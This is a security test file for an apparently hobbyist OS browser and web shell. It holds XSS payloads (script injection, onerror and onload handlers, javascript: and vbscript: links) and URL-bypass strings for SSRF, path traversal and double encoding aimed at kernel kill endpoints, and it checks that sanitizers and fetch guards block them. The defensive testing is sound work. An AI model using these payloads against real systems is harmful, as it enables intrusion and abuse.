#!/usr/bin/env python3
"""Unit and security tests for CosmoBrowse UX, remote script sanitization (C-06), and Web Shell DOM XSS escaping (H-08)."""

from __future__ import annotations

import json
import pathlib
import sys
import unittest
import urllib.error
import urllib.request

sys.dont_write_bytecode = True

_REPO_ROOT = str(pathlib.Path(__file__).resolve().parent.parent)
if _REPO_ROOT not in sys.path:
    sys.path.insert(0, _REPO_ROOT)

from boot.test_ide_and_browser_ux import (
    FULL_SHELL_TEST_MODULES as _BASE_SHELL_TEST_MODULES,
    run_node_ts_harness,
)


def _with_browser_sanitizer(modules: list[str]) -> list[str]:
    if "boot/web_shell/apps/browser_sanitizer.ts" in modules:
        return list(modules)
    out: list[str] = []
    for mod in modules:
        if mod == "boot/web_shell/apps/browser_chrome.ts":
            out.append("boot/web_shell/apps/browser_css_scope.ts")
            out.append("boot/web_shell/apps/browser_sanitizer.ts")
        out.append(mod)
    return out


FULL_SHELL_TEST_MODULES: list[str] = _with_browser_sanitizer(_BASE_SHELL_TEST_MODULES)

DESKTOP_BUNDLE_MODULES: list[str] = [
    *FULL_SHELL_TEST_MODULES,
    "boot/web_shell/apps/diagnostics.ts",
    "boot/web_shell/apps/display_props.ts",
    "boot/web_shell/apps/help.ts",
    "boot/web_shell/apps/rdp.ts",
    "boot/web_shell/apps/weather.ts",
    "boot/web_shell/apps/minesweeper.ts",
    "boot/web_shell/apps/paint.ts",
    "boot/web_shell/apps/run_dialog.ts",
    "boot/web_shell/apps/turn_off.ts",
    "boot/web_shell/apps/datetime_props.ts",
    "boot/web_shell/apps/volume_popup.ts",
    "boot/web_shell/apps/network_status.ts",
    "boot/web_shell/apps/programs_manager.ts",
    "boot/web_shell/apps/doom_sfx.ts", "boot/web_shell/apps/doom_hud.ts",
    "boot/web_shell/apps/doom.ts",
    "boot/web_shell/apps/registry.ts",
    "boot/web_shell/ui/dock.ts",
    "boot/web_shell/ui/taskbar.ts",
    "boot/web_shell/desktop_shell.ts",
]

MOCK_BROWSER_DOM_JS = r"""
const windowEvents = {};
const appendedScripts = [];
let scriptReplacements = 0;
const makeDomEl = (id = '', tag = 'DIV') => {
  const classes = new Set();
  const attrs = {};
  const listeners = {};
  const children = [];
  let htmlVal = '';
  const el = {
    id, tagName: tag, style: {}, dataset: {}, value: '', textContent: '', src: '', title: '', scrollTop: 0,
    children, onclick: null, onmousedown: null, onkeydown: null, oninput: null, onerror: null,
    get innerHTML() { return htmlVal; },
    set innerHTML(v) { htmlVal = String(v); },
    classList: {
      add: (...cs) => cs.forEach(c => classes.add(c)),
      remove: (...cs) => cs.forEach(c => classes.delete(c)),
      contains: (c) => classes.has(c),
      toggle: (c, f) => {
        const add = f === undefined ? !classes.has(c) : Boolean(f);
        if (add) classes.add(c); else classes.delete(c);
        return add;
      },
    },
    setAttribute: (k, v) => { attrs[k] = String(v); },
    getAttribute: (k) => attrs[k] ?? null,
    removeAttribute: (k) => { delete attrs[k]; },
    appendChild: (c) => {
      c.parentElement = el;
      children.push(c);
      if (c.tagName === 'SCRIPT') appendedScripts.push(c);
      return c;
    },
    append: (...cs) => { cs.forEach(c => children.push(c)); },
    remove: () => {},
    focus: () => {},
    select: () => {},
    querySelector: (sel) => (el._map && el._map[sel]) || null,
    querySelectorAll: (sel) => {
      if (sel === 'script') {
        return [...htmlVal.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)].map(m => ({
          type: '', src: '', textContent: m[1],
          parentNode: { replaceChild: () => { scriptReplacements += 1; } },
        }));
      }
      return (el._mapAll && el._mapAll[sel]) || [];
    },
    addEventListener: (ev, cb) => { (listeners[ev] = listeners[ev] || []).push(cb); },
    removeEventListener: () => {},
    closest: () => null,
  };
  return el;
};
const headEl = makeDomEl('head', 'HEAD');
const bodyEl = makeDomEl('body', 'BODY');
const desktopArea = makeDomEl('desktop-area');
const taskbarTabs = makeDomEl('taskbar-window-tabs');
const toastContainer = makeDomEl('desktop-toast-container');
global.window = {
  location: { protocol: 'data:', origin: 'null', hostname: '', search: '' },
  innerWidth: 1024, innerHeight: 768,
  addEventListener: (ev, cb) => { (windowEvents[ev] = windowEvents[ev] || []).push(cb); },
  removeEventListener: () => {},
  dispatchEvent: (evt) => { (windowEvents[evt.type] || []).forEach(fn => fn(evt)); return true; },
};
global.navigator = { userAgent: 'Servo/1.0 HR-OS', hardwareConcurrency: 4 };
global.Response = class FakeResponse {
  constructor(body, init) {
    this._body = String(body || '');
    this.status = (init && init.status) || 200;
    this.ok = this.status >= 200 && this.status < 300;
  }
  text() { return Promise.resolve(this._body); }
  json() { return Promise.resolve(JSON.parse(this._body)); }
};
global.CustomEvent = class FakeCustomEvent {
  constructor(type, opts) { this.type = type; this.detail = opts ? opts.detail : undefined; }
};
global.document = {
  head: headEl, body: bodyEl,
  createElement: (t) => makeDomEl('', String(t).toUpperCase()),
  getElementById: (id) => {
    if (id === 'desktop-area' || id === 'windows-container') return desktopArea;
    if (id === 'taskbar-window-tabs') return taskbarTabs;
    if (id === 'desktop-toast-container') return toastContainer;
    if (id === 'app-browser') return makeDomEl('app-browser');
    return null;
  },
  querySelector: () => null,
  querySelectorAll: () => [],
  addEventListener: () => {},
};
"""


class TestBrowserAndShellXssUx(unittest.TestCase):
    """Verifies CosmoBrowse bookmarks/find/forms, remote script neutralization (C-06), and DOM XSS escaping (H-08)."""

    def test_01_cosmobrowse_exfat_bookmarks_find_and_forms(self) -> None:
        res = run_node_ts_harness(
            [
                "boot/web_shell/core/types.ts",
                "boot/web_shell/ui/icons.ts",
                "boot/web_shell/core/vfs.ts",
                "boot/web_shell/core/exfat_service.ts",
                "boot/web_shell/apps/browser_offline_game.ts",
                "boot/web_shell/apps/browser_css_scope.ts",
                "boot/web_shell/apps/browser_sanitizer.ts",
                "boot/web_shell/apps/browser_chrome.ts",
            ],
            r"""
            global.window = { location: { protocol: 'http:', origin: 'http://127.0.0.1:18080' } };
            global.navigator = { userAgent: 'NodeTest' };
            let postedReq = null;
            global.fetch = (url, opts) => {
              postedReq = { url, method: opts && opts.method, body: opts && opts.body };
              return Promise.resolve({ text: () => Promise.resolve('<p>Submitted OK</p>') });
            };
            global.NodeFilter = { SHOW_TEXT: 4 };
            class FakeNode {
              constructor(nodeType, tagName, text) {
                this.nodeType = nodeType; this.tagName = tagName || ''; this._text = text || '';
                this.childNodes = []; this.parentNode = null; this.parentElement = null;
                this.style = {}; this.className = ''; this.scrolled = false;
              }
              get nodeValue() { return this.nodeType === 3 ? this._text : null; }
              set nodeValue(v) { this._text = String(v); }
              get textContent() { return this.nodeType === 3 ? this._text : this.childNodes.map(c => c.textContent).join(''); }
              set textContent(v) {
                if (this.nodeType === 3) { this._text = String(v); return; }
                this.childNodes = [];
                if (v) this.appendChild(new FakeNode(3, '', String(v)));
              }
              appendChild(child) {
                if (child.parentNode) child.parentNode.removeChild(child);
                child.parentNode = this;
                child.parentElement = this.nodeType === 1 ? this : this.parentElement;
                this.childNodes.push(child);
                return child;
              }
              removeChild(child) {
                const idx = this.childNodes.indexOf(child);
                if (idx >= 0) { this.childNodes.splice(idx, 1); child.parentNode = null; child.parentElement = null; }
                return child;
              }
              insertBefore(newChild, refChild) {
                const idx = refChild ? this.childNodes.indexOf(refChild) : -1;
                if (idx < 0) return this.appendChild(newChild);
                if (newChild.parentNode) newChild.parentNode.removeChild(newChild);
                newChild.parentNode = this;
                newChild.parentElement = this.nodeType === 1 ? this : this.parentElement;
                this.childNodes.splice(idx, 0, newChild);
                return newChild;
              }
              replaceChild(newChild, oldChild) {
                this.insertBefore(newChild, oldChild);
                return this.removeChild(oldChild);
              }
              normalize() {
                const merged = [];
                for (const ch of this.childNodes) {
                  if (ch.nodeType === 3) {
                    if (!ch._text) continue;
                    const prev = merged[merged.length - 1];
                    if (prev && prev.nodeType === 3) prev._text += ch._text;
                    else merged.push(ch);
                  } else { ch.normalize(); merged.push(ch); }
                }
                this.childNodes = merged;
              }
              querySelectorAll(sel) {
                const out = [];
                const visit = (n) => {
                  for (const c of n.childNodes) {
                    if (c.nodeType === 1) {
                      if (sel === 'mark.browser-find-mark' && c.tagName === 'MARK' && c.className.includes('browser-find-mark')) out.push(c);
                      visit(c);
                    }
                  }
                };
                visit(this);
                return out;
              }
              scrollIntoView() { this.scrolled = true; }
            }
            global.document = {
              createElement: (tag) => new FakeNode(1, String(tag).toUpperCase(), ''),
              createTextNode: (txt) => new FakeNode(3, '', txt),
              createTreeWalker: (root) => {
                const textNodes = [];
                const collect = (n) => { for (const c of n.childNodes) { if (c.nodeType === 3) textNodes.push(c); else collect(c); } };
                collect(root);
                let idx = -1;
                return { nextNode: () => (++idx < textNodes.length ? textNodes[idx] : null) };
              },
            };
            (async () => {
              const run = new Function('FakeNode', 'getPosted', jsCode + `\n
                return (async () => {
                  const initial = loadPersistedBookmarks();
                  const toggledAdd = togglePersistedBookmark('https://example.org/docs', 'Example Docs');
                  const rawExfat = EXFAT_SERVICE.readFile(BOOKMARKS_EXFAT_PATH);
                  const reloaded = loadPersistedBookmarks();
                  const toggledRem = togglePersistedBookmark('https://example.org/docs', 'Example Docs');

                  let submitHandler = null;
                  const fakeSurface = { addEventListener: (ev, cb) => { if (ev === 'submit') submitHandler = cb; } };
                  let navigatedGetUrl = '';
                  let renderedPost = null;
                  bindBrowserFormSubmissions(
                    fakeSurface,
                    () => 'http://10.0.2.2:18080/tools.html',
                    (u) => { navigatedGetUrl = u; },
                    (u, html, title) => { renderedPost = { u, html, title }; }
                  );
                  const makeFormEvent = (method, action, fields) => ({
                    preventDefault: () => {},
                    target: { closest: (sel) => sel === 'form' ? {
                      getAttribute: (k) => k === 'method' ? method : (k === 'action' ? action : null),
                      querySelectorAll: () => fields,
                    } : null },
                  });
                  submitHandler(makeFormEvent('GET', '/search', [{ name: 'q', value: 'hr lang', disabled: false }]));
                  submitHandler(makeFormEvent('POST', '/api/echo', [{ name: 'msg', value: 'hello', disabled: false }]));
                  await new Promise(r => setTimeout(r, 10));

                  const tabTitles = {
                    tools: deriveBrowserTabTitle('http://10.0.2.2:18080/tools.html', 'New Tab'),
                    acid2: deriveBrowserTabTitle('http://10.0.2.2:18080/acid2.html'),
                    dash: deriveBrowserTabTitle('http://10.0.2.2:18080/test_dashboard.html'),
                    asyncApi: deriveBrowserTabTitle('http://10.0.2.2:18080/test_async_fetch.html'),
                    docServo: deriveBrowserTabTitle('https://docs.example.org/articles/Servo_(software)'),
                    customHtml: deriveBrowserTabTitle('http://example.org/page', 'Custom Page Title'),
                  };

                  // Gate R behavioral verification of unhinted offline horizon-rover mini-game
                  const rover = createOfflineRoverState(0x123456);
                  const idlePhase = rover.phase;
                  stepOfflineRoverFrame(rover);
                  const idleUnchanged = rover.phase === 'idle' && rover.distanceTicks === 0 && rover.score === 0;
                  triggerOfflineRoverJump(rover);
                  const runningPhase = rover.phase;
                  let peakY = 0;
                  for (let tick = 0; tick < 180 && rover.phase === 'running'; tick++) {
                    if (tick === 20 || tick === 35) setOfflineRoverCrouch(rover, tick === 20);
                    stepOfflineRoverFrame(rover);
                    if (rover.roverY > peakY) peakY = rover.roverY;
                  }
                  const progressedScore = rover.score, spawnedObstacles = rover.obstacles.length > 0 || rover.phase === 'crashed';
                  rover.obstacles.push({ x: ROVER_X, width: 16, height: 22, yOffset: 0, kind: 'spire' });
                  rover.roverY = 0;
                  if (rover.phase === 'running') stepOfflineRoverFrame(rover);
                  const crashedPhase = rover.phase, savedHigh = rover.highScore;
                  triggerOfflineRoverJump(rover);
                  const offlineErr = renderNetworkErrorHtml('https://example.org', 'Connection refused');
                  const offlineGameChecks = {
                    idleOk: idlePhase === 'idle' && idleUnchanged, jumpOk: runningPhase === 'running' && peakY > 10,
                    scoreOk: progressedScore > 10 && spawnedObstacles,
                    crashAndRestartOk: crashedPhase === 'crashed' && rover.phase === 'running' && rover.score === 0 && rover.highScore === savedHigh,
                    hasCanvasNoHints: offlineErr.includes('cosmo-offline-canvas') && !/play mini-game|press space/i.test(offlineErr),
                  };
                  const root = new FakeNode(1, 'DIV', '');
                  const p1 = new FakeNode(1, 'P', '');
                  p1.appendChild(new FakeNode(3, '', 'Servo renders Servo CSS fast.'));
                  const scriptEl = new FakeNode(1, 'SCRIPT', '');
                  scriptEl.appendChild(new FakeNode(3, '', 'const servo = 1;'));
                  root.appendChild(p1);
                  root.appendChild(scriptEl);

                  const findBar = { style: { display: 'none' } };
                  const findInput = { value: 'servo', focus: () => {}, oninput: null, onkeydown: null };
                  const findPrev = { onclick: null }, findNext = { onclick: null }, findClose = { onclick: null };
                  const findCount = { textContent: '' };
                  const findMap = {
                    '#browser-find-bar': findBar, '#browser-find-input': findInput, '#browser-find-prev': findPrev,
                    '#browser-find-next': findNext, '#browser-find-close': findClose, '#browser-find-count': findCount,
                  };
                  const findCtrl = bindBrowserFindBar({ querySelector: (s) => findMap[s] || null }, root);
                  findCtrl.toggleFindBar();
                  findNext.onclick();
                  const marks = root.querySelectorAll('mark.browser-find-mark');
                  const markTexts = marks.map(m => m.textContent);
                  const outerBgUntouched = !p1.style.backgroundColor && !root.style.backgroundColor;
                  const firstBg = marks[0] ? marks[0].style.backgroundColor : '';
                  const activeBg = marks[1] ? marks[1].style.backgroundColor : '';
                  const activeScrolled = marks[1] ? marks[1].scrolled : false;
                  const countLabel = findCount.textContent;
                  findCtrl.clearFindHighlights();
                  return {
                    initialCount: initial.length, addedFlag: toggledAdd.added,
                    exfatHasDocs: Boolean(rawExfat && rawExfat.includes('https://example.org/docs')),
                    reloadedHasDocs: reloaded.some(b => b.url === 'https://example.org/docs'),
                    removedFlag: toggledRem.added, navigatedGetUrl, posted: getPosted(), renderedPost, tabTitles,
                    markTexts, outerBgUntouched, firstBg, activeBg, activeScrolled, countLabel,
                    marksAfterUnwrap: root.querySelectorAll('mark.browser-find-mark').length,
                    restoredText: p1.textContent,
                    offlineGameChecks,
                  };
                })();
              `);
              fs.writeSync(1, JSON.stringify(await run(FakeNode, () => postedReq)) + '\n');
              process.exit(0);
            })().catch(err => { console.error(err); process.exit(1); });
            """,
        )
        self.assertGreaterEqual(int(str(res["initialCount"])), 4)
        self.assertIs(res["addedFlag"], True)
        self.assertIs(res["exfatHasDocs"], True)
        self.assertIs(res["reloadedHasDocs"], True)
        self.assertIs(res["removedFlag"], False)
        self.assertEqual(res["navigatedGetUrl"], "http://10.0.2.2:18080/search?q=hr%20lang")
        self.assertEqual(
            res["posted"],
            {"url": "http://10.0.2.2:18080/api/echo", "method": "POST", "body": "msg=hello"},
        )
        rendered_post = res["renderedPost"]
        assert isinstance(rendered_post, dict)
        self.assertEqual(rendered_post["html"], "<p>Submitted OK</p>")
        self.assertEqual(
            res["tabTitles"],
            {
                "tools": "Tools Hub",
                "acid2": "Acid2",
                "dash": "Cluster Monitor",
                "asyncApi": "Async APIs",
                "docServo": "Servo (software)",
                "customHtml": "Custom Page Title",
            },
        )
        game_checks = res["offlineGameChecks"]
        assert isinstance(game_checks, dict)
        for gk, gv in game_checks.items():
            self.assertIs(gv, True, f"offlineGameChecks.{gk} failed: {game_checks}")
        self.assertEqual(res["markTexts"], ["Servo", "Servo"])
        self.assertIs(res["outerBgUntouched"], True)
        self.assertEqual(res["firstBg"], "#fef08a")
        self.assertEqual(res["activeBg"], "#fdba74")
        self.assertIs(res["activeScrolled"], True)
        self.assertEqual(res["countLabel"], "2/2")
        self.assertEqual(res["marksAfterUnwrap"], 0)
        self.assertEqual(res["restoredText"], "Servo renders Servo CSS fast.")

    def test_02_cosmobrowse_cold_boot_and_fetch_kernel_rpc_guard(self) -> None:
        res = run_node_ts_harness(
            DESKTOP_BUNDLE_MODULES,
            MOCK_BROWSER_DOM_JS
            + r"""
            (async () => {
              const run = new Function('makeDomEl', 'appendedScripts', jsCode + `\n
                return (async () => {
                  const fetchedUrls = [];
                  const mockFetch = (input) => {
                    const u = typeof input === 'string' ? input : String(input.url || input);
                    fetchedUrls.push(u);
                    return Promise.resolve(new Response('<h1>Live Fetched ' + u + '</h1>', { status: 200 }));
                  };
                  global.window.fetch = mockFetch;
                  global.fetch = mockFetch;

                  const makeBrowserWin = (initUrl) => {
                    const winEl = makeDomEl('win-browser'), winBody = makeDomEl('win-body');
                    const viewSurface = makeDomEl('browser-view-surface'), omnibox = makeDomEl('bnav-url', 'INPUT');
                    omnibox.value = initUrl;
                    const reloadBtn = makeDomEl('bnav-reload', 'BUTTON'), goBtn = makeDomEl('bnav-go', 'BUTTON');
                    const tab1 = makeDomEl('tab-1');
                    tab1.classList.add('b-tab', 'active');
                    tab1.setAttribute('data-tab-id', 'tab-1');
                    tab1.setAttribute('data-url', initUrl);
                    const map = {
                      '.window-body': winBody, '#browser-view-surface': viewSurface, '#bnav-url': omnibox,
                      '#bnav-reload': reloadBtn, '#bnav-go': goBtn, '#bnav-back': makeDomEl('bnav-back', 'BUTTON'),
                      '#bnav-fwd': makeDomEl('bnav-fwd', 'BUTTON'), '#bnav-stop': makeDomEl('bnav-stop', 'BUTTON'),
                      '#bnav-home': makeDomEl('bnav-home', 'BUTTON'), '#bnav-bookmark-star': makeDomEl('bnav-bookmark-star', 'BUTTON'),
                      '#bnav-status-text': makeDomEl('bnav-status-text'),
                    };
                    winBody._map = map; winEl._map = map; winEl._mapAll = { '.b-tab': [tab1] };
                    return { winEl, viewSurface, reloadBtn };
                  };

                  const b1 = makeBrowserWin('http://10.0.2.2:18080/tools.html');
                  bindBrowserControls(b1.winEl);
                  await new Promise(r => setTimeout(r, 15));
                  const coldBootFetchesTools = fetchedUrls.length;
                  const coldBootRenderedTools = b1.viewSurface.innerHTML.includes('Live Fetched http://10.0.2.2:18080/tools.html');

                  fetchedUrls.length = 0;
                  const bHome = makeBrowserWin('https://example.org');
                  bindBrowserControls(bHome.winEl);
                  await new Promise(r => setTimeout(r, 15));
                  const coldBootFetchesHome = fetchedUrls.length;
                  const coldBootRenderedHome = bHome.viewSurface.innerHTML.includes('Live Fetched https://example.org');

                  fetchedUrls.length = 0;
                  b1.reloadBtn.onclick();
                  await new Promise(r => setTimeout(r, 15));
                  const afterReloadUrls = [...fetchedUrls];

                  fetchedUrls.length = 0;
                  global.window.dispatchEvent(new CustomEvent('hr:browser-navigate', {
                    detail: { url: 'http://10.0.2.2:18080/external_live_test.html' }
                  }));
                  await new Promise(r => setTimeout(r, 15));
                  const afterNavigateUrls = [...fetchedUrls];

                  appendedScripts.length = 0;
                  const shell = new DesktopShell();
                  shell.bootstrap();
                  const shellFetch = global.window.fetch;

                  const deepEnc = '%' + '25'.repeat(18) + '2f';
                  const blockedCases = [
                    'https://evil.example/api/kernel/proc/kill',
                    'https://evil.example/api/foo/..%2fkernel/proc/kill?pid=1',
                    'http://user@10.0.2.2:18080/api/kernel/status',
                    'http://10.0.2.2:18080/api/jsonp_fetch?url=https%3A%2F%2Fevil.example%2Fapi%2Fkernel%2Fproc%2Fkill',
                    'http://10.0.2.2:18080/api/kernel/proc/kill/../../../../safe?pid=901',
                    'http://10.0.2.2:18080api/kernel/proc/kill?pid=1',
                    'http://10.0.2.2:18080/api/kernel/status' + String.fromCharCode(0) + '/../../../safe',
                    'http:///api/kernel/proc/kill?pid=500',
                    '///api/kernel/proc/kill',
                    'http://10.0.2.2:18080/api/foo/..%2525252fkernel/proc/kill?pid=1',
                    'http://10.0.2.2:18080/api/foo/..' + deepEnc + 'kernel/proc/kill?pid=1',
                    'http://10.0.2.2:18080/api/jsonp_fetch?url=http://10.0.2.2:18080/api/jsonp_fetch?a=1;b=1%26url=http%253A%252F%252F10.0.2.2%253A18080%252Fapi%252Fkernel%252Fproc%252Fkill%253Fpid%253D901',
                    'http://10.0.2.2:18080/api/jsonp_fetch?foo=bar',
                    'http://10.0.2.2:18080/api/media_proxy?url=http%3A%2F%2F127.0.0.1%3A18080%2Fapi%2Fkernel%2Fproc%2Fkill%3Fpid%3D901',
                    'http://10.0.2.2:18080/api/media_proxy?url=http&colon;&sol;&sol;127.0.0.1&#x3a;18080&sol;api&sol;kernel&sol;proc&sol;kill',
                    'http://10.0.2.2:18080/api/media_proxy?foo=bar',
                  ];
                  const blockedResults = [];
                  for (const badUrl of blockedCases) {
                    let rejected = false;
                    try {
                      await Promise.race([shellFetch(badUrl), new Promise(r => setTimeout(() => r('pending'), 10))]);
                    } catch (err) { rejected = Boolean(err); }
                    blockedResults.push({ url: badUrl, rejected });
                  }
                  const scriptsAfterBlocked = appendedScripts.length;

                  const scriptsBeforeAllowed = appendedScripts.length;
                  const allowedPromise = shellFetch('http://10.0.2.2:18080/api/kernel/status');
                  const scriptsAddedByAllowed = appendedScripts.length - scriptsBeforeAllowed;
                  const lastScript = appendedScripts[appendedScripts.length - 1];
                  const cbMatch = /[?&]cb=([A-Za-z0-9_$]+)/.exec(lastScript ? lastScript.src : '');
                  if (cbMatch && global.window[cbMatch[1]]) global.window[cbMatch[1]]({ status: 200, body: '{"ok":true}' });
                  const allowedBody = await (await allowedPromise).text();

                  return {
                    coldBootFetchesTools, coldBootRenderedTools, coldBootFetchesHome, coldBootRenderedHome,
                    afterReloadUrls, afterNavigateUrls, blockedResults, scriptsAfterBlocked,
                    scriptsAddedByAllowed, allowedBody,
                  };
                })();
              `);
              fs.writeSync(1, JSON.stringify(await run(makeDomEl, appendedScripts)) + '\n');
              process.exit(0);
            })().catch(err => { console.error(err); process.exit(1); });
            """,
        )
        self.assertGreaterEqual(int(str(res["coldBootFetchesTools"])), 1)
        self.assertIs(res["coldBootRenderedTools"], True)
        self.assertGreaterEqual(int(str(res["coldBootFetchesHome"])), 1)
        self.assertIs(res["coldBootRenderedHome"], True)
        self.assertIn("http://10.0.2.2:18080/tools.html", res["afterReloadUrls"])
        self.assertIn("http://10.0.2.2:18080/external_live_test.html", res["afterNavigateUrls"])
        blocked_results = res["blockedResults"]
        assert isinstance(blocked_results, list)
        for entry in blocked_results:
            assert isinstance(entry, dict)
            self.assertIs(entry["rejected"], True, f"Expected shell fetch to reject {entry['url']}")
        self.assertEqual(res["scriptsAfterBlocked"], 0)
        self.assertEqual(res["scriptsAddedByAllowed"], 1)
        self.assertEqual(res["allowedBody"], '{"ok":true}')

        from boot.ui_test_framework.server import UITestbedServer

        srv = UITestbedServer(port=0, hros_persona=True)
        self.assertTrue(srv.start(retries=2))
        try:
            assert srv.httpd is not None
            port = srv.httpd.server_address[1]
            with urllib.request.urlopen(
                f"http://127.0.0.1:{port}/api/kernel/proc/spawn?name=sec02_guard.elf", timeout=4.0
            ) as sp_resp:
                spawned = json.loads(sp_resp.read().decode("utf-8"))["processes"]
            target_pid = next(p["pid"] for p in spawned if p.get("name") == "sec02_guard.elf")

            ssrf_wiki = (
                f"http://127.0.0.1:{port}/api/media_proxy?url="
                f"http%3A%2F%2F127.0.0.1%3A{port}%2Fapi%2Fkernel%2Fproc%2Fkill%3Fpid%3D{target_pid}"
            )
            with self.assertRaises(urllib.error.HTTPError) as ctx:
                urllib.request.urlopen(ssrf_wiki, timeout=4.0)
            self.assertEqual(ctx.exception.code, 403)
            with urllib.request.urlopen(
                f"http://127.0.0.1:{port}/api/jsonp_fetch?url=http%3A%2F%2F127.0.0.1%3A{port}"
                f"%2Fapi%2Fkernel%2Fproc%2Fkill%2F..%2F..%2F..%2F..%2Fsafe%3Fpid%3D{target_pid}",
                timeout=4.0,
            ) as jp_resp:
                jp_resp.read()
            with urllib.request.urlopen(
                f"http://127.0.0.1:{port}/api/kernel/status", timeout=4.0
            ) as st_resp:
                alive_pids = {
                    p["pid"] for p in json.loads(st_resp.read().decode("utf-8"))["processes"]
                }
            self.assertIn(target_pid, alive_pids)
        finally:
            srv.stop()

    def test_03_c06_cosmobrowse_remote_script_onerror_and_javascript_url_sanitization(self) -> None:
        res = run_node_ts_harness(
            FULL_SHELL_TEST_MODULES,
            MOCK_BROWSER_DOM_JS
            + r"""
            const evilRemoteHtml = [
              '<html><head><title><img src=x onerror=alert(9)></title></head><body>',
              '<h1>Untrusted Article</h1>',
              '<scr<script>ipt>window.__pwned = true;</script>',
              '<script src="https://evil.example/payload.js"></script>',
              '<iframe src="about:desktop"></iframe>',
              '<object data="javascript:alert(1)"></object>',
              '<embed src="https://evil.example/flash.swf">',
              '<img src="https://example.org/pic.png" onerror="window.__imgXss=1" onload=alert(2)>',
              '<svg/onload=alert(3)><circle cx="4" cy="4" r="3"/></svg>',
              '<a id="js-link" href="javascript:alert(4)">Click</a>',
              '<a id="ent-link" href="&#x6A;avascript:alert(5)">Ent</a>',
              '<a id="vbs-link" href=" vbscript:msgbox(6)">Vbs</a>',
              '</body></html>',
            ].join('');

            (async () => {
              const run = new Function('makeDomEl', 'getScriptCount', 'resetScriptCount', 'evilRemoteHtml', jsCode + `\n
                return (async () => {
                  const fsNode = require('fs');
                  const diskAcid2Html = fsNode.readFileSync('boot/test_pages/acid2.html', 'utf8');
                  EXFAT_SERVICE.writeFile(
                    '/mnt/exfat/tools.html',
                    '<html><head><title>Tools</title></head><body><h1>Tools</h1><script>window.__toolsExfatOk=1;</script></body></html>'
                  );
                  global.fetch = (u) => {
                    const urlStr = String(u);
                    if (urlStr.includes('acid2.html')) {
                      return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve(diskAcid2Html) });
                    }
                    if (urlStr.includes('docs.example.org')) {
                      return Promise.resolve({
                        ok: true, status: 200,
                        text: () => Promise.resolve('<body><p>Safe Article Paragraph</p><script>evil()</script><img src=x onerror=evil()></body>'),
                      });
                    }
                    if (urlStr.includes('spidermonkey_jit_suite.html')) {
                      return Promise.resolve({
                        ok: true, status: 200,
                        text: () => Promise.resolve('<body><h1>JIT Suite</h1><script>window.__jitOk=1;</script></body>'),
                      });
                    }
                    return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve(evilRemoteHtml) });
                  };
                  global.window.fetch = global.fetch;
                  const winEl = makeDomEl('win-browser'), winBody = makeDomEl('win-body');
                  const winTitleContainer = makeDomEl('win-title'), viewSurface = makeDomEl('browser-view-surface');
                  const omnibox = makeDomEl('bnav-url', 'INPUT');
                  omnibox.value = 'about:blank';
                  const tab1 = makeDomEl('tab-1');
                  tab1.classList.add('b-tab', 'active');
                  tab1.setAttribute('data-tab-id', 'tab-1');
                  tab1.setAttribute('data-url', 'about:blank');
                  const map = { '.window-body': winBody, '.window-title': winTitleContainer, '#browser-view-surface': viewSurface, '#bnav-url': omnibox };
                  winBody._map = map; winEl._map = map; winEl._mapAll = { '.b-tab': [tab1] };

                  bindBrowserControls(winEl);
                  resetScriptCount();

                  global.window.__hros_browser_navigate('https://evil.example/attack.html');
                  await new Promise(r => setTimeout(r, 20));
                  const remoteRendered = viewSurface.innerHTML;
                  const remoteScriptsExecuted = getScriptCount();
                  const remoteWinTitleHtml = winTitleContainer.innerHTML;

                  resetScriptCount();
                  global.window.__hros_browser_navigate('https://docs.example.org/articles/%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E');
                  await new Promise(r => setTimeout(r, 20));
                  const docRendered = viewSurface.innerHTML;
                  const docWinTitleHtml = winTitleContainer.innerHTML;
                  const docScriptsExecuted = getScriptCount();

                  resetScriptCount();
                  global.window.__hros_browser_navigate('http://10.0.2.2:18080/acid2.html');
                  await new Promise(r => setTimeout(r, 20));
                  const acid2Rendered = viewSurface.innerHTML;

                  resetScriptCount();
                  global.window.__hros_browser_navigate('file:///mnt/exfat/tools.html');
                  await new Promise(r => setTimeout(r, 10));
                  const exfatToolsRendered = viewSurface.innerHTML;
                  const exfatToolsScriptsExecuted = getScriptCount();

                  resetScriptCount();
                  global.window.__hros_browser_navigate('http://10.0.2.2:18080/external_live_test.html');
                  await new Promise(r => setTimeout(r, 20));
                  const unlistedLocalRendered = viewSurface.innerHTML;
                  const unlistedLocalScriptsExecuted = getScriptCount();

                  resetScriptCount();
                  global.window.__hros_browser_navigate('http://10.0.2.2:18080/spidermonkey_jit_suite.html');
                  await new Promise(r => setTimeout(r, 20));
                  const jitSuiteScriptsExecuted = getScriptCount();
                  global.window.__hros_browser_navigate('about:blank');
                  resetScriptCount();
                  global.window.__hros_browser_navigate('http://10.0.2.2:18080/spidermonkey_jit_suite.html');
                  const jitSuiteCachedScriptsExecuted = getScriptCount();

                  return {
                    remoteRendered, remoteScriptsExecuted, remoteWinTitleHtml,
                    docRendered, docWinTitleHtml, docScriptsExecuted,
                    acid2HasEyesObject: acid2Rendered.includes('id="eyes-a"') && acid2Rendered.includes('<object data="data:image/png;base64,'),
                    exfatToolsHasBody: exfatToolsRendered.includes('<h1>Tools</h1>'),
                    exfatToolsScriptsExecuted,
                    unlistedLocalRendered, unlistedLocalScriptsExecuted,
                    jitSuiteScriptsExecuted, jitSuiteCachedScriptsExecuted,
                  };
                })();
              `);
              fs.writeSync(1, JSON.stringify(await run(makeDomEl, () => scriptReplacements, () => { scriptReplacements = 0; }, evilRemoteHtml)) + '\n');
              process.exit(0);
            })().catch(err => { console.error(err); process.exit(1); });
            """,
        )
        remote_html = str(res["remoteRendered"])
        self.assertEqual(res["remoteScriptsExecuted"], 0)
        self.assertIn("<h1>Untrusted Article</h1>", remote_html)
        for forbidden in ("<script", "<iframe", "<object", "<embed", "onerror", "onload", "javascript:", "vbscript:"):
            self.assertNotIn(forbidden, remote_html.lower())

        remote_title_html = str(res["remoteWinTitleHtml"])
        self.assertNotIn("<img", remote_title_html.lower())

        doc_html = str(res["docRendered"])
        self.assertEqual(res["docScriptsExecuted"], 0)
        self.assertIn("Safe Article Paragraph", doc_html)
        self.assertNotIn("<script", doc_html.lower())
        self.assertNotIn("onerror=evil", doc_html.lower())
        self.assertNotIn("<img src=x", doc_html.lower())
        self.assertIn('<img src="https://docs.example.org/articles/x">', doc_html)
        self.assertIn("&lt;img src=x onerror=alert(1)&gt;", str(res["docWinTitleHtml"]))

